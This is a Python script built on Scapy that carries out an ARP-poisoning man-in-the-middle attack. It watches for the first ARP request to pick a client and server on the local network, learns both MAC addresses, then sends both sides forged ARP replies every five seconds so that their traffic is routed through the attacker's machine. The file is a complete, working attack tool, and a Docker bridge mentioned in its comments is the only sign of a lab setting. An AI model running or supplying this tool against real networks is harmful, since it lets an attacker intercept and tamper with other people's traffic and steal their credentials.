from scapy.all import ARP, Ether, conf, get_if_hwaddr, sendp, srp, AsyncSniffer
from colorama import Fore, Style, init as colorama_init
from time import sleep

"""
Works with IPv4 packets.

Bootstrap:
  It waits for the first ARP *request* on the wire, and from it labels the
  requester as the client and the requestee as the server.

  It then actively ARP-resolves both IPs itself. On a switched / bridged L2
  (like a Docker bridge) the victim<->server reply is unicast and never reaches
  a third party, so we CANNOT passively sniff it. Instead the attacker sends its
  own ARP requests; the replies come straight back to us because we are the
  requester, which is how we learn clientMAC and serverMAC on a switch.

  It then forges poisoned ARP replies to both the client and the server and
  resends them every 5 seconds until the script is aborted, so each side keeps
  believing the attacker's MAC owns the other's IP.
"""

colorama_init()

def info(msg):
    print(f"{Fore.CYAN}[*]{Style.RESET_ALL} {msg}")

def good(msg):
    print(f"{Fore.GREEN}[+]{Style.RESET_ALL} {msg}")

def warn(msg):
    print(f"{Fore.YELLOW}[!]{Style.RESET_ALL} {msg}")

# MAC of the interface we attack from. Default is the MAC of the IPv4 interface;
# may need switching depending on the interface used.
selfMAC = get_if_hwaddr(conf.iface)
info(f"Attacking from {conf.iface} ({selfMAC})")

# Learn the client/server pair from the first ARP request we see.
requestARP = []
serverIP, clientIP = None, None

def packet_handler(pkt):
    """Latch onto the first ARP request we see and read off the two IPs."""
    if ARP not in pkt:
        return
    # We only care about ARP requests (op=1). The first one we see is enough to
    # label the client and server.
    if pkt[ARP].op == 1 and not requestARP:
        requestARP.append(pkt)
        global serverIP, clientIP
        serverIP = pkt[ARP].pdst
        clientIP = pkt[ARP].psrc

info("Waiting for the first ARP request to pick a client/server pair...")
sniffer = AsyncSniffer(filter="arp", prn=packet_handler)
sniffer.start()
while not requestARP:
    sleep(1)
sniffer.stop()
good(f"client = {clientIP}   server = {serverIP}")

# Resolve both MACs by sending our own ARP requests (on a switch).
def resolve_mac(ip):
    """Broadcast an ARP request for ip and return the MAC that answers us."""
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
        timeout=2, retry=3, verbose=0,
    )
    for _, reply in ans:
        return reply[ARP].hwsrc
    return None

clientMAC = resolve_mac(clientIP)
serverMAC = resolve_mac(serverIP)

if not clientMAC or not serverMAC:
    warn(f"Could not resolve both MACs (client={clientMAC}, server={serverMAC}). Aborting.")
    raise SystemExit(1)

good(f"client {clientIP} is at {clientMAC}")
good(f"server {serverIP} is at {serverMAC}")

# Build the two ARP replies we will send to poison both sides.
# To the client: "serverIP is at <our MAC>"  -> client sends server-bound traffic to us.
client_reply = Ether(dst=clientMAC) / ARP(
    op=2, psrc=serverIP, hwsrc=selfMAC, pdst=clientIP, hwdst=clientMAC,
)
# To the server: "clientIP is at <our MAC>"  -> server sends client-bound traffic to us.
server_reply = Ether(dst=serverMAC) / ARP(
    op=2, psrc=clientIP, hwsrc=selfMAC, pdst=serverIP, hwdst=serverMAC,
)

# Keep sending the two replies every 5 seconds until the user aborts.
info("Poisoning both sides every 5s. Ctrl+C to stop.")
try:
    while True:
        sendp(client_reply, verbose=0)
        sendp(server_reply, verbose=0)
        good(f"sent: {serverIP} is-at {selfMAC} -> {clientIP} | "
             f"{clientIP} is-at {selfMAC} -> {serverIP}")
        sleep(5)
except KeyboardInterrupt:
    warn("Stopped. (ARP caches will recover on their own once poisoning stops.)")
